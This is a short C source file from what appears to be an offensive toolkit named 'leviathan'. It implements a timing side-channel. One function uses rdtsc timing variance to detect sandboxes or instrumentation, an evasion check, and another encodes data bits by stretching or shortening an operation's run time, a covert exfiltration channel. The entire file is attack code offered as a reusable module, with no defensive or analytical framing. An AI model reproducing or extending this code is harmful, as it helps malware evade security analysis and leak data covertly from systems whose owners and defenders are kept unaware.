#include "../include/leviathan.h"
/* timing_channel.c — physical timing side-channel.
 * Measures sub-microsecond timing variations to leak data or fingerprint
 * hardware. Based on Jitter-based covert channels. */
u64 lv_timing_measure(void(*fn)(void*),void*ctx){
 u64 t0=__rdtsc();fn(ctx);u64 t1=__rdtsc();return t1-t0;
}
int lv_timing_detect_jitter(const u64*samples,int n,u64 threshold){
 /* flag if variance exceeds threshold — sandbox/instrumentation signal */
 double mean=0;for(int i=0;i<n;i++)mean+=samples[i];mean/=n;
 double var=0;for(int i=0;i<n;i++){double d=samples[i]-mean;var+=d*d;}var/=n;
 return var>threshold;
}
void lv_timing_exfil_bit(int bit,u64(*target_op)(void),u64 baseline){
 /* encode bit by modulating timing of an operation: 1 = slow, 0 = fast */
 if(bit){while(target_op()<baseline+50);}else{target_op();}
}
